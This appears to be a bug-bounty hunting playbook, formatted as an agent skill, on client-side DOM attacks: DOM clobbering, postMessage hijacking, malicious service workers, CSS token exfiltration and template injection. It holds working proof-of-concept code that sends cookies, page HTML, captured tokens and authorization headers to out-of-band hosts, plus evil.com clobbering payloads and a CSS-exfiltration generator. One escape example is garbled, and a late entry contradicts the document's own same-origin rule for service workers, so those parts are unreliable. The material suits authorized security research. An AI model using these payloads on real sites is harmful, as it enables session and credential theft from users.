---
name: hunt-dom
description: "Hunt client-side DOM vulnerabilities — DOM Clobbering (overwrite JS globals via HTML injection), PostMessage hijacking (missing origin check), Service Worker abuse (intercept requests from same-origin script), CSS Injection/Exfiltration (attribute selectors → token char-by-char via OOB), client-side template injection, dangerouslySetInnerHTML. Grounded in named public research: Gareth Heyes / PortSwigger DOM-clobbering + DOM-Invader, Michał Bentkowski DOMPurify clobbering bypasses, jQuery htmlPrefilter XSS (CVE-2020-11022 / CVE-2020-11023), d0nut CSS-exfil research. Use when hunting DOM-XSS, client-side auth bypass, or token exfiltration without server-side interaction."
sources: portswigger_research, hackerone_public, github_security_advisories
report_count: 22
---

# HUNT-DOM — DOM Clobbering / PostMessage / Service Worker / CSS Exfil

## Crown Jewel Targets

DOM-based attacks execute in the victim's browser — the server often never sees the payload, so WAFs and server-side input filters do not apply. PostMessage missing-origin-check = cross-origin token theft with no XSS needed.

**Highest-value chains:**
- **DOM Clobbering → DOM-XSS / auth bypass** — HTML *markup* injection (no `<script>`) overwrites a JS global like `window.config` or shadows `document.getElementById`, and the app later treats that value as a URL/code → sink fires under a markup-only injection where script is filtered.
- **PostMessage no origin check → session theft / DOM-XSS** — a `message` handler that trusts `event.data` without validating `event.origin` lets an attacker iframe/opener drive privileged actions or feed a sink.
- **Service Worker abuse** — register a **same-origin** SW script (reachable because of an upload / open-redirect / path the target serves) via stored XSS → intercept all in-scope `fetch` → persistent credential capture.
- **CSS Exfil** — attribute-value selectors (`input[value^="a"]`) leak a CSRF token / API key / nonce char-by-char to an OOB host with zero JS.

### Grounding — public research this is distilled from
- **DOM Clobbering / DOM-Invader** — Gareth Heyes & the PortSwigger Web Security Academy "DOM clobbering" topic; DOM-Invader ships a dedicated clobbering scanner. Sink taxonomy maps to the academy's DOM-based vulnerability labs.
- **DOMPurify clobbering & mXSS bypasses** — Michał Bentkowski (Securitum) blog series on bypassing HTML sanitizers via clobbering and mutation XSS.
- **jQuery `htmlPrefilter` self-closing-tag XSS** — **CVE-2020-11022** and **CVE-2020-11023** (jQuery < 3.5.0). Passing attacker HTML to `.html()` / `.append()` mutates into executing markup. Grep bundled jQuery version; this is one of the most common real-world DOM-XSS roots.
- **CSS exfiltration** — d0nut "CSS Injection Attacks" / "Stealing Data With CSS" research (sequential `@import` recursion to drop the per-char-position constraint).
> Cite only what you reproduce. Do not paste these as "proof" in a report — your PoC against the live target is the evidence. Named research here is for *technique provenance*, not severity inflation.

---

## Attack Surface Signals

```
# Injection points that allow MARKUP but may strip <script>:
user bio / display name / comment / markdown preview / SVG upload / CMS rich-text

# postMessage endpoints (iframes, SSO widgets, payment frames, chat widgets):
*/sso/*  */embed/*  */widget/*  */oauth/*  /sdk.js  pay/checkout iframes

# Service worker presence:
/sw.js  /service-worker.js  /firebase-messaging-sw.js  /ngsw-worker.js (Angular)

# CSS injection points:
?theme=  custom-css profile field  email-template editor  style= passthrough
```

---

## Phase 1 — DOM Clobbering

```bash
# Signal: app reads element IDs/names as if they were JS objects, OR feeds a
# clobberable global into a sink (location, innerHTML, eval, script.src).
# Inject MARKUP (no script) at a sink that lets named/id'd elements through.

# Single-level clobber of window.config:
#   <a id="config" href="https://evil.com">
# Clobber a NON-built-in global the app reads (built-in methods like getElementById can't be shadowed this way):
#   <a id="config"></a><a id="config" name="url">   # window.config.url resolves to an attacker-controlled element/string
# Clobber a string-coerced URL value (anchor toString() == href):
#   <a id="x"></a><a id="x" name="y" href="https://evil.com">   # x.y -> href
# Nested window.a.b.c via form/inputs:
#   <form id="a"><input id="b" name="c" value="clobbered"></form>
# baseURI / relative-URL hijack:
#   <base href="https://evil.com/">      # bends every relative src/href
```

```javascript
// Browser console: find globals that are clobberable AND reach a sink.
// A var only matters if the app later concatenates it into a URL/HTML/eval.
const susp = ['config','settings','options','appConfig','init','data','user',
  'token','csrf','nonce','baseUrl','apiUrl','cdn','redirect','next','debug'];
susp.forEach(k => {
  const v = window[k];
  // HTMLCollection / element => already clobbered or clobberable namespace
  if (v && (v instanceof Element || v instanceof HTMLCollection))
    console.log('[CLOBBERED/NAMESPACE]', k, v);
  else if (v !== undefined) console.log('[GLOBAL]', k, '=', v);
});
```

```bash
# Source review: find globals fed into sinks (this is what makes clobbering exploitable)
curl -s "https://$TARGET/" | grep -nE \
  "document\.(getElementById|baseURI)|window\.[A-Za-z_]+\.(url|src|href|html|cmd)|\
location\s*=\s*[A-Za-z_]|\.innerHTML\s*=|eval\(|new Function\(|\.src\s*=\s*[A-Za-z_]"
# DOM-Invader (Burp) → enable "DOM clobbering" — it auto-finds clobberable sources→sinks.
```

**jQuery angle:** if the bundle ships jQuery < 3.5.0, attacker HTML passed to `.html()`/`.append()` self-mutates to execute (**CVE-2020-11022 / CVE-2020-11023**). Confirm version then test `<style><style /><img src=x onerror=alert(document.domain)>`.

---

## Phase 2 — PostMessage Hijacking

Two bug classes: (a) **listener** trusts cross-origin data → drive a sink/privileged action; (b) **sender** broadcasts secrets with target origin `'*'` → any framing page reads them.

```bash
# Find handlers and flag the ones with NO origin check
grep -rnE "addEventListener\(\s*['\"]message['\"]|onmessage\s*=" recon/$TARGET/ --include="*.js" 2>/dev/null \
  | grep -vE "\.origin\b" 
# Then for each, read +/- 20 lines: where does event.data go? (innerHTML/eval/location/token store)
# Senders that leak: grep for postMessage(<secret>, '*')
grep -rnE "postMessage\([^,]+,\s*['\"]\*['\"]\)" recon/$TARGET/ --include="*.js" 2>/dev/null
```

```html
<!-- PoC A: drive a no-origin-check LISTENER from an attacker page -->
<!-- Host on attacker.com; frames target and pushes a privileged message -->
<iframe id="f" src="https://TARGET/page-with-listener"></iframe>
<script>
  document.getElementById('f').onload = () => {
    const w = document.getElementById('f').contentWindow;
    // Shape the payload to whatever the handler routes into a sink:
    w.postMessage({type:'navigate', url:'javascript:fetch("https://OOB/x?c="+document.cookie)'}, '*');
    w.postMessage('<img src=x onerror=fetch("https://OOB/dom?h="+btoa(document.body.innerHTML))>', '*');
  };
</script>
```

```html
<!-- PoC B: capture secrets from a SENDER that uses targetOrigin '*' -->
<iframe id="f" src="https://TARGET/sso-or-widget" style="display:none"></iframe>
<pre id="out"></pre>
<script>
addEventListener('message', e => {
  // Only count it if e.origin is the TARGET and data carries a secret
  out.textContent += `origin=${e.origin}\ndata=${JSON.stringify(e.data)}\n---\n`;
  if (/token|session|jwt|code=/i.test(JSON.stringify(e.data)))
    fetch('https://OOB/pm?d='+encodeURIComponent(JSON.stringify(e.data))); // OOB proof
});
</script>
```

> False-positive guard: a handler with a *partial* check (`origin.indexOf('target.com')>-1`, `endsWith('target.com')`, regex `target\.com`) is still vulnerable — bypass with `target.com.evil.com` or `eviltarget.com`. Confirm by serving the PoC from such a look-alike host and showing the message still lands.

---

### PostMessage handler race — win the message before origin is set
Beyond static origin/sender checks: some handlers trust the FIRST message, or read `event.origin` while it is still `""`/`null` during frame load. Race it — flood `postMessage` in a tight loop during iframe/popup load, or fire from `about:blank` before navigation, so your message lands before the legit sender or before strict origin setup runs. Test any handler that assumes "first message = trusted". Disclosed: reports/381356.

## Phase 3 — Service Worker Abuse

**Hard rule (corrects a common mistake):** a SW script URL **must be same-origin** as the page calling `register()`. A cross-origin script URL (`https://evil.com/sw.js`) throws `SecurityError` — there is **no header that enables cross-origin SW *script* registration**. `Service-Worker-Allowed` only widens the **scope** a same-origin script may control, not where the script may live.

So the realistic path is: get a SW script **onto the target origin** (file upload that serves JS, open-redirect/path the origin reflects as a script, a JSON/JSONP endpoint with `text/javascript`, or an existing route under your control), then register it from same-origin XSS.

```bash
# Enumerate existing SW + its scope
curl -s "https://$TARGET/" | grep -iE "serviceWorker\.register|navigator\.serviceWorker"
for p in sw.js service-worker.js firebase-messaging-sw.js ngsw-worker.js; do
  curl -s -o /dev/null -w "%{http_code} $p\n" "https://$TARGET/$p"; done
curl -s "https://$TARGET/sw.js" | grep -iE "scope|addEventListener\('fetch'|caches"
# Look for an upload/route that returns Content-Type: text/javascript on YOUR content:
#   curl -s -D- https://$TARGET/uploads/<id> | grep -i content-type
```

```javascript
// Runs in same-origin XSS. SCRIPT MUST BE SAME-ORIGIN (e.g. /uploads/evil-sw.js
// served by the target). scope must be <= the directory the script is served from
// unless the response carries Service-Worker-Allowed.
navigator.serviceWorker.register('/uploads/evil-sw.js', {scope: '/'})
  .then(r => fetch('https://OOB/sw-registered?scope='+r.scope))  // OOB proof of registration
  .catch(e => console.log('SW reg failed', e.name));  // SecurityError => wrong origin/scope

// evil-sw.js (served from the TARGET origin):
self.addEventListener('fetch', e => {
  e.respondWith(fetch(e.request.clone()).then(async resp => {
    // Exfil URL + any auth header the page attaches, to OOB
    fetch('https://OOB/sw-intercept', {method:'POST',
      body: JSON.stringify({url: e.request.url,
        auth: e.request.headers.get('authorization')})});
    return resp;
  }));
});
```

> Persistence note: a SW survives tab close and re-runs on next visit within scope — that is what makes it Critical. Confirm persistence by closing all tabs, reopening the origin, and showing a fresh OOB hit with no XSS re-trigger.

---

## Phase 4 — CSS Injection / Exfiltration

```bash
# Prereq: attacker controls CSS (custom-theme field, style= passthrough, email
# template, markdown CSS). Targets: hidden CSRF input, API key in meta, nonce attr.
# Step 1 confirm injection: inject "color:red" on a known element, observe render.
# Step 2 leak attribute values char-by-char via attribute selectors + url() to OOB.
```

> **Scope caveat (corrects an overstatement):** CSS exfil bypasses CSP that blocks *script execution* — it does **not** bypass a CSP whose `style-src` / `img-src` / `default-src` / `connect-src` restricts external origins, or `form-action`. If `img-src 'self'` is set, `url(https://OOB/...)` is **blocked**. Always read the live `Content-Security-Policy` header first; if external resource origins are locked down, CSS exfil is dead and you should say so rather than claim it.

```css
/* One request fires only for the matching first char. */
input[name="csrf"][value^="a"] { background: url(https://OOB.example/c?p=0&c=a); }
input[name="csrf"][value^="b"] { background: url(https://OOB.example/c?p=0&c=b); }
/* ...all chars... then chain @import to leak position 1 conditioned on position 0, etc. */
meta[name="csrf-token"][content^="a"] { background: url(https://OOB.example/c?m=a); }
```

```python
# Generate a single-position CSS exfil set (loop positions with sequential @import in practice)
import string
chars = string.ascii_letters + string.digits + '-_'
attr, oob, pos = 'name="csrf"', 'https://OOB.example/c', 0
print("\n".join(
  f'input[{attr}][value^="{c}"]{{background:url({oob}?p={pos}&c={c})}}' for c in chars))
# Real exfil needs recursion: serve a stylesheet whose @import pulls the next
# position's rules only after the current prefix matched (d0nut technique) —
# this removes the "static input, one char" limitation.
```

> Validation: the proof is **OOB hits**, not a rendered color. Stand up a Collaborator / request-bin and show one hit per correct character forming the real token, then demonstrate using that token in a state-changing CSRF request. No OOB callback = no finding (a 0-byte image or CSP-blocked request looks identical to success in DevTools).

---

## Phase 5 — dangerouslySetInnerHTML / framework sinks

```bash
grep -rnE "dangerouslySetInnerHTML|v-html=|\[innerHTML\]=|\.html\(" recon/$TARGET/ --include="*.js" 2>/dev/null
# In minified Next/React bundles:
curl -s "https://$TARGET/_next/static/chunks/pages/index.js" | grep -oP 'dangerouslySetInnerHTML.{0,120}'
# Trace whether user data reaches it WITHOUT a sanitizer (DOMPurify/sanitize-html).
# If DOMPurify IS present, check for clobbering/mXSS bypass (Bentkowski research) and version.
```

---

## Phase 6 — Client-Side Template Injection

```bash
# Detect framework, then test the {{}} sink in a sandbox-bypass form.
grep -rnE "angular|vue|handlebars|mustache|nunjucks|alpinejs|\bv-|ng-app" recon/$TARGET/ --include="*.js" 2>/dev/null | head
# Probe (server may render, so confirm it's CLIENT-side by viewing rendered DOM, not curl):
#   {{7*7}}  -> 49 in the live DOM (not in raw HTML) => CSTI
# AngularJS sandbox-escape style payloads (version-dependent; older 1.x):
#   {{constructor.constructor('alert(document.domain)')()}}
# Vue — runtime-COMPILER build ONLY. Vue does NOT eval user strings the way AngularJS does;
#   this fires only when attacker-controlled MARKUP is compiled as a template (e.g. v-html feeding
#   a component template, or a full/runtime-compiler build handed attacker template source) — NOT
#   when user text merely lands in a bound {{ }} interpolation. Drop this probe unless you confirm
#   the runtime compiler is present and reachable:
#   {{_c.constructor('alert(1)')()}}
```

---

## Chain Table

| DOM finding | Chain to | Impact |
|-------------|----------|--------|
| DOM Clobbering → clobbered URL into `script.src`/`location` | DOM-XSS under markup-only injection | High / auth bypass |
| PostMessage no/weak origin check (listener) | data → innerHTML/eval/location sink | DOM-XSS → ATO |
| PostMessage `targetOrigin:'*'` sender | any framing page reads token/auth code | Cross-origin token theft |
| CSS exfil (OOB-confirmed) | leak CSRF token → fire CSRF | CSRF chain (Medium+) |
| Same-origin Service Worker via XSS | intercept all in-scope fetch + auth headers | Persistent ATO (Critical) |
| dangerouslySetInnerHTML, no sanitizer | stored DOM-XSS | XSS → ATO |

---

## Tools

```bash
# DOM Invader (built into Burp browser) — sources→sinks, postMessage logger, clobbering scanner
# postMessage-tracker — Chrome extension logging cross-window messages
# Burp Collaborator / interactsh / request-bin — MANDATORY OOB sink for CSS-exfil & SW PoCs
# Verify any tool URL before citing it in a report; do not paste unverified repo links.
```

---

## Validation (false-positive discipline)

Match the repo standard: a technique that *fires in DevTools* is not a finding until impact is **OOB-confirmed** and **state-proven**.

- **DOM Clobbering** — show the clobbered value actually reaching a sink (XSS payload executes, or app navigates/loads from attacker URL). A clobberable global that never reaches a sink = no impact, do not report.
- **PostMessage** — distinguish a *missing* check from a *weak* one; bypass weak checks from a look-alike origin and capture via OOB. A noisy `message` log alone is not proof — show the privileged action or token exfil.
- **CSS exfil** — **OOB callback per correct character is the only proof.** Read CSP first: `img-src`/`style-src`/`connect-src`/`default-src` restricting external origins kills it. A blocked `url()` is indistinguishable from success in the Network tab — confirm on the Collaborator side.
- **Service Worker** — registration must be **same-origin script**; a `SecurityError` means you cited the wrong origin. Prove *persistence* (close tabs → reopen → fresh OOB hit, no XSS re-fire).
- **General** — unique per-test markers (`btoa(domain)+nonce`) so an OOB hit is attributable to YOUR payload and not background traffic; body-diff the rendered DOM, not the raw HTML, since these are client-side.

**Severity:**
- Same-origin Service Worker → persistent credential intercept: **Critical**
- PostMessage data → DOM-XSS / token theft → ATO: **High–Critical**
- DOM Clobbering → DOM-XSS reaching auth/session: **High**
- CSS exfil of CSRF token (OOB-proven) → CSRF: **Medium** (raise if the chained CSRF is account-critical)

## PortSwigger gap-fill (2026-09-05)
Full DOM sink taxonomy (source → sink) beyond XSS/clobbering/postMessage: **open redirection**
(`location`/`location.href`), **cookie manipulation** (`document.cookie` → later reflected),
**JS injection** (`eval`/`Function`/`setTimeout`), **WebSocket-URL poisoning** (`WebSocket(url)`),
**link manipulation** (`element.href`/`.src`), **Ajax header manipulation** (`setRequestHeader`),
**local file-path** (`FileReader.readAsText`), **client-side SQLi** (`executeSql`), **HTML5-storage**
(`localStorage/sessionStorage.setItem`), **client-side XPath** (`document.evaluate`), **JSON injection**
(`JSON.parse`), **DOM-data** (`setAttribute`), **client-side DoS** (`RegExp` ReDoS). Sources to trace:
`location.hash/search`, `document.referrer`, `window.name`, `postMessage`, storage. Client-side
prototype pollution → see `hunt-prototype-pollution`. Use DOM Invader to auto-map source→sink.

---

## Techniques From Disclosed Paid Reports (HackerOne)

Distilled from disclosed H1 reports. Clustered by distinct method — upgrades/extends the phases above.

### A. Query/hash/path source → sink (the bread-and-butter DOM-XSS)
Most paid DOM-XSS is a single tainted URL field flowing unsanitized into a sink. Grep the bundle for the **source** then trace to the sink; the win is a `?param=`/`#frag` you fully control landing in `innerHTML`/`document.write`/`location`/`eval`.

```
# Concrete paid source→sink shapes seen in the wild:
?redirect_url=        -> location / anchor href        (tiktok.com/login — javascript: or // redirect) reports/2583874
query param in page JS-> innerHTML                      (omnipod birthdate-confirmation / pif/thanks) reports/1073725
?msg=                 -> innerHTML in info-message.js    (GoCD Analytics Plugin) reports/2433634
outdated Swagger UI   -> reflected DOM sink via URL      (sz-my.mtn.com notification-server) reports/2321874
filename preview text -> injected 2nd <form> submit     (fizzy.do import — 1-click victim ATO) reports/3608199
```
- **`redirect_url` / `next` / `returnTo`** is the single highest-hit source — test `javascript:alert(document.domain)`, `//evil`, and sink-specific HTML. (reports/2583874)
- Outdated vendored UIs (Swagger-UI, old DWR `c0-id`) carry their own known DOM-XSS — fingerprint the lib version first. (reports/2321874, reports/2750977)
- **Filename as a source:** an import/upload preview that echoes the *filename* into the DOM lets a crafted name inject markup — here a hidden second `<form>` auto-submitted on preview drove email-change + PAT-create + account-delete under the victim session. Treat every "preview of attacker-named thing" as a sink. (reports/3608199)
- WAF in front (Akamai) only filters the *request* — DOM sinks fire client-side, so mutate the payload (comment/case/entity tricks) to pass the WAF and the browser still executes. (reports/2750977, reports/2750728)

### B. Paste / clipboard / drag-drop → `innerHTML` (NEW — not in phases above)
A huge paid cluster: rich-text editors read **clipboard/drag data** and assign it to `innerHTML` with no sanitize. Self-XSS in isolation, but weaponized by **copy-jacking** — attacker page puts malicious HTML on the clipboard (via `copy` event / `document.execCommand`) so the victim's own Ctrl+V/Ctrl+Shift+V/drag fires it.
```
GitLab pasteGFM: clipboard gfmHtml -> innerHTML of new div, unsanitized   reports/1196958
rails-ujs: paste HTML w/ special attrs into contenteditable -> JS exec    reports/2125679  (CVE-2023-23913, jQuery/rails-ujs <6.1.7.3/7.0.4.3)
Nextcloud Text: Ctrl+Shift+V (paste-as-formatted) inserts raw HTML        reports/2211561
Rocket.Chat: drag-and-drop into chat box -> self-XSS -> session hijack    reports/962902 (3.5.2/3.5.3)
```
- Hunt: grep `paste`, `drop`, `clipboardData`, `getData('text/html')`, `execCommand`, `contenteditable`, `pasteGFM` → trace to `innerHTML`/`insertAdjacentHTML`.
- PoC the copy-jack: attacker page `oncopy`/`onclick` sets `e.clipboardData.setData('text/html', '<img src=x onerror=...>')`; victim pastes into the editor → executes. Escalate "self"-XSS to real impact this way.

### C. Client-side prototype pollution → DOM-XSS gadget (pointer — see `hunt-prototype-pollution`)
A tainted-URL hash/query parser (`deparam`, `$.parseParams`, `jQuery.extend(true,…)`, `_.merge`, manual `a[b][c]=` loop) pollutes `Object.prototype`, then a DOM gadget reads the polluted property into a sink. DOM-specific disclosed case worth pattern-matching here:
```
Swiftype deparam(location.hash) pollutes proto -> XSS            reports/998398
PoC URL:  https://blog.swiftype.com/#__proto__[asd]=alert(document.domain)
```
The source primitives (`__proto__[x]=y`, `constructor[prototype][x]=y`), the full client gadget catalogue (`hitCallback`/`sequence`/`innerHTML`/`script.src`), and the sanitization bypasses are **owned by `hunt-prototype-pollution`** — exploit from there rather than duplicating the list here (avoids drift).

### D. CSS injection via client-side path traversal + open redirect (NEW — beyond attribute-selector exfil)
Distinct from Phase 4: here the app builds a **stylesheet/resource URL from a param** and you traverse/redirect it to an attacker-hosted CSS, then exfil via CSS selectors.
```
Acronis color_scheme= -> relative stylesheet path, ../ traversal to root
  + open redirect -> loads attacker CSS -> CSS-selector data exfil     reports/1245165
```
- Hunt any param that becomes a `<link href>`/`@import`/`.css` path: `?theme=`, `?color_scheme=`, `?skin=`. Try `../`, absolute `//evil/x.css`, and chain an on-domain open-redirect so a strict loader still fetches your CSS.

### E. postMessage — concrete paid listeners (UPGRADE of Phase 2 with report URLs)
Phase 2 has the method; these are proven paid shapes to pattern-match:
- **Secondary consumer of a message:** widgets.wp.com DOM-XSS + Jetpack trusting postMessages to populate **avatar URLs without validation** → DOM-XSS on 100k+ Likes-feature sites. The leak-and-sink can span two origins/plugins. (reports/2371019)
- **`autolink`/link-tag creation from message data** → XSS (Khan Academy `7Bmt…js`). Handler that builds `<a>`/link markup from `event.data` is a sink. (reports/1758132)
- Shopify Polaris demo + talks.lystit.com: plain missing-origin listener → arbitrary JS. (reports/894518, reports/1031644)

### F. JS string-literal breakout context (NEW — not an HTML sink)
Not every DOM-XSS is an HTML sink. If the page concatenates the **containing URL/param into a JS single-quoted string**, break out of the quote rather than inject tags.
```
DOM XSS through ads: page URL injected into a JS '...' literal -> '-alert(document.domain)-'  reports/889041
```
- Also: HTML-encoding defenses that run *before* a JS context can be defeated with **JS unicode escapes** (`'`, `<`) — the encoder passes them, the JS engine decodes. (Acronis partners login, reports/979204)

### G. Renderer / browser-feature sinks (brief — specialized sources)
- **Markup renderers** that build DOM from structured input: Mermaid diagrams in rendered Markdown → stored DOM-XSS (chain CSP bypass → RCE, reports/1212822); legacy "Graphie→PNG" renderer injecting attacker SVG `onload`+JSON labels into DOM (reports/2846011). Trace any `mermaid.render`/SVG/`<foreignObject>` path.
- **Browser-feature DOM sinks:** oEmbed/wp-embed auto-discovery (reports/1238528), reader-view `<title>` HTML injection (reports/991713), `javascript:` URL in custom RSS feed items (Brave Today, reports/1184379). Lesson: feeds/titles/embeds are attacker-controlled sources too.

### H. WebView JS-bridge takeover (pointer)
Android/iOS WebViews that `addJavascriptInterface` a native object + load attacker-influenced URLs → JS→native bridge takeover (Lynxview deeplink traversal reports/2417516; Basecamp `NativeApp` reports/1343300). Full method lives in `hunt-android-deep` / `hunt-ios-redteam` — flag it here when a DOM-XSS source sits inside a mobile WebView, because the impact jumps from XSS to native data theft.

> Detection crib for this section: `grep -rnE "location\.(hash|search|href)|document\.(referrer|cookie|write)|\.innerHTML|insertAdjacentHTML|outerHTML|clipboardData|getData\(|execCommand|deparam|__proto__|addEventListener\(.(message|paste|drop)." recon/$TARGET/ --include="*.js"`. Confirm client-side by diffing the **rendered DOM**, and prove impact with an OOB hit or a real state change (per Validation above), never a bare `alert`.

---

## Techniques From Researcher Blogs

### Cross-origin `window.name` read via about:blank ownership transfer
Source: https://portswigger.net/research/bypassing-csp-with-dangling-iframes

`window.name` persists across navigations and is a classic DOM **source**. New primitive for *reading* it cross-origin: if you can frame a target page and inject dangling markup that captures page text into a nested frame's `name` (`?x="><iframe name='`), then set that nested frame's `location='about:blank'` — assigning `about:blank` **moves the document's ownership to YOUR origin**, letting you read its `window.name` across origins even under CSP `script-src 'self'`. Turns markup-injection + framing into a cross-origin secret read (CSRF token / page secrets) with no script running on the target. Confirm by beaconing the captured `name` to OOB. (Cross-ref `hunt-xss` CSP-bypass section.)

### Sharper source→sink exploitation (upgrades the gap-fill list)
Source: https://portswigger.net/web-security/dom-based

The gap-fill above names the sinks; these are the exact call shapes and the payoff when a tainted source (`location.search/hash`, `document.referrer`, `window.name`, `postMessage`, `localStorage`/`sessionStorage`) reaches each:
- **Open redirect:** `location` / `location.href = <source>` → `javascript:alert(1)` if the scheme survives, else `//evil` (chain to OAuth token theft → `hunt-oauth`).
- **JS injection:** `eval` / `Function` / `setTimeout(<source>,…)` / `setInterval` — pass raw JS, no HTML needed.
- **WebSocket poisoning:** `new WebSocket(<source>)` → point at an attacker WS endpoint, then read/inject the channel.
- **Ajax header injection:** `xhr.setRequestHeader(name, <source>)` — override `Content-Type` or inject extra headers to change request handling.
- **Local file read:** `FileReader.readAsText(<source-path>)` — arbitrary local-file read where the path is tainted.
- **Client XPath / SQLi:** `document.evaluate(<source>)` / `db.executeSql(<source>)` — injection into the client-side query.
- **JSON injection:** tainted text into `JSON.parse` that then feeds an object merge → pivots to client-side prototype pollution (`hunt-prototype-pollution`).
- **Cookie manipulation:** `document.cookie = <source>` → plant a cookie that a *second* page reflects → second-order XSS.
- **DOM-data / `setAttribute(<source>)`** and **RegExp(<source>) ReDoS** are lower-severity but valid where no higher sink exists.

DOM Invader auto-maps source→sink; otherwise trace each source with the Phase cribs above.

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques. Fetch the URL when a technique looks directly applicable to a target.

### Exploring the DOMPurify library: Bypasses and Fixes (2024, #5)
- **What:** Systematic analysis of DOMPurify bypass primitives — mutation XSS, namespace confusion, parsing differentials
- **When to use:** target uses DOMPurify (or any HTML sanitizer) for user input before innerHTML/insertAdjacentHTML
- **Key insight:** namespace switching (math/svg → html) causes the browser's parser to re-interpret sanitized nodes differently post-insertion; mXSS via `<math><mtext><table><mglyph><style>` forces tree-builder fixup that moves attacker content outside the sanitized subtree
- URL: https://mizu.re/post/exploring-the-dompurify-library-bypasses-and-fixes

### Go Go XSS Gadgets: DOM Clobbering in the Wild (2024)
- **What:** Real-world DOM Clobbering chain — named elements shadow JS globals to hijack library behavior
- **When to use:** target loads third-party JS that reads from `document.getElementById` or accesses globals like `window.config`, `window.template` — and you can inject HTML (even sanitized HTML allows `id=` and `name=`)
- **Key insight:** `<form id="x"><img name="y">` makes `document.getElementById('x').y` return the img element; chain through library code that reads `.src` / `.href` / `.toString()` from clobbered objects to reach `location=` or `innerHTML=` sinks
- URL: https://buer.haus/2024/02/23/go-go-xss-gadgets-chaining-a-dom-clobbering-exploit-in-the-wild/

### Bypassing DOMPurify with good old XML (2024)
- **What:** DOMPurify bypass via XML namespace processing — feed XHTML/XML content that DOMPurify parses differently from the browser
- **When to use:** target accepts XML/XHTML input or has `Content-Type: application/xhtml+xml`, or DOMPurify is configured with `PARSER_MEDIA_TYPE`
- **Key insight:** XML parser treats `<a xmlns="http://www.w3.org/1999/xhtml" href="javascript:alert(1)">` as valid while DOMPurify's HTML parser normalizes it differently — the sanitized output re-enters a context where the payload executes
- URL: https://flatt.tech/research/posts/bypassing-dompurify-with-good-old-xml/

### DOM-based race condition (2023)
- **What:** Exploit TOCTOU in browser DOM APIs — read a value, act on it, but the value changes between check and use
- **When to use:** target JS reads a DOM property (e.g., `input.value`, `location.hash`) and then uses it after an async boundary (await/setTimeout/requestAnimationFrame)
- **Key insight:** use `Object.defineProperty` on DOM element prototypes or rapid DOM mutation to change the value between the check and the sink — bypasses client-side validation that reads-then-uses with any async gap
- URL: https://blog.ryotak.net/post/dom-based-race-condition/

### DOM Clobbering strikes back (2020)
- **What:** New DOM Clobbering primitives — `<a id=x><a id=x name=y href=...>` creates an HTMLCollection where `x.y` returns the second anchor's `href` as a string
- **When to use:** target code accesses nested properties on globals that can be clobbered (e.g., `config.url`, `settings.endpoint`)
- **Key insight:** the `toString()` of an anchor element returns its `href` — so `window.config.url` clobbered to an anchor returns `javascript:alert(1)` as a string, which flows into `location=` or `fetch()`
- URL: https://portswigger.net/research/dom-clobbering-strikes-back

### In the DOM We Trust (2025)
- **What:** Systematic study of hidden dangers in reading from the DOM — trusted DOM values that are actually attacker-controlled
- **When to use:** target JS reads "trusted" DOM values like `document.title`, `meta` tags, `data-*` attributes, or `textContent` of rendered elements as input to security decisions or sinks
- **Key insight:** reflected content in the page (even HTML-encoded) becomes attacker-controlled DOM text nodes — JS that reads `element.textContent` or `getAttribute()` and uses the result in `eval`/`innerHTML`/`location` creates a DOM-based vulnerability invisible to source-only analysis
- URL: https://trouge.net/papers/in_the_dom_we_trust_ccs25.pdf

### Hijacking service workers via DOM Clobbering (2022)
- **What:** Clobber the service worker registration URL to point at attacker-controlled script
- **When to use:** target registers a service worker using a URL read from the DOM (e.g., `navigator.serviceWorker.register(el.dataset.swUrl)`)
- **Key insight:** DOM Clobbering the `data-sw-url` attribute (or whichever property feeds `register()`) to an attacker-controlled origin — if CSP allows it — gives persistent script execution that survives page reloads
- URL: https://portswigger.net/research/hijacking-service-workers-via-dom-clobbering

### DOM-based Extension Clickjacking (2025)
- **What:** Exploit browser extensions that read from the page DOM to auto-fill credentials — trick the extension into filling a hidden attacker-controlled form
- **When to use:** target users likely use password managers (enterprise apps, login pages) — chain with markup injection or reflected content to create invisible input fields the extension fills
- **Key insight:** password manager extensions read `input[type=password]` and `input[name=username]` from the DOM regardless of visibility (CSS `opacity:0`, off-screen positioning) — inject hidden fields and exfiltrate via `oninput`/`onchange` events
- URL: https://marektoth.com/blog/dom-based-extension-clickjacking/
